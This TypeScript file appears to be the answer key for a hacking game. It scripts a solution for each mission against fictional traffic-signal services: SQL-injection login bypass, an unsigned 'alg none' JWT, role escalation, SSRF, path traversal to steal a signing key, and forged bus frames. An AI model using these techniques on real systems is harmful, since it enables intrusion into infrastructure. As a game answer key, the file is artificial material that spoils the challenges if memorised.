import type { Game } from '../src/game';
import { missions } from '../src/missions';
import { run } from '../src/shell/shell';

/** Spoilers: one working way through every mission, as typed in the console. */
export const solutions: Record<string, (game: Game) => void> = {
  'day-shift': (g) => {
    run(g, `curl -H "X-Api-Key: day-shift" -d '{"phase":"EW"}' http://signals.veresk.test/api/signals/J15`);
  },
  cabinet: (g) => {
    run(g, 'curl -d "user=service&pass=tl300" http://cabinet.veresk.test/service/login');
    run(g, 'curl -d "signal=J02&phase=NS" http://cabinet.veresk.test/service/phase');
  },
  neighbour: (g) => {
    run(g, `curl -X PUT -H "Authorization: Bearer roadworks-22" -d '{"phase":"EW"}' http://api.veresk.test/v1/signals/J29`);
  },
  promotion: (g) => {
    run(g, 'A="Authorization: Bearer intern-7"');
    run(g, `curl -X PATCH -H "$A" -d '{"role":"operator"}' http://office.veresk.test/api/profile`);
    run(g, `curl -H "$A" -d '{"phase":"EW"}' http://office.veresk.test/api/signals/J07`);
  },
  login: (g) => {
    run(g, `curl -d "user=n.orlova' --&pass=x" http://desk.veresk.test/login`);
    run(g, 'curl -d "signal=J35&phase=NS" http://desk.veresk.test/phase');
  },
  badge: (g) => {
    g.vars.T = run(g, `jwt sign '{"alg":"none","typ":"JWT"}' '{"sub":"visitor","role":"operator"}'`);
    run(g, `curl -H "Authorization: Bearer $T" -d '{"phase":"EW"}' http://pass.veresk.test/signals/J08`);
  },
  ambulance: (g) => {
    g.vars.C = run(g, 'crc a5 1f 10 01');
    run(g, 'bus send a5 1f 10 01 $C');
  },
  camera: (g) => {
    run(g, 'curl "http://cams.veresk.test/snapshot?url=http://10.20.0.2/set?node=J07%26phase=NS"');
  },
  night: (g) => {
    const env = run(g, 'curl "http://night.veresk.test/files?name=....//config/app.env"');
    g.vars.K = /JWT_KEY=(\S+)/.exec(env)![1];
    g.vars.T = run(g, `jwt sign '{"alg":"HS256","typ":"JWT"}' '{"role":"operator","district":"*"}' $K`);
    run(g, `curl -H "Authorization: Bearer $T" -d '{"phase":"EW"}' http://night.veresk.test/signals/J22`);
  },
};

export const byId = (id: string) => missions.find((m) => m.id === id)!;
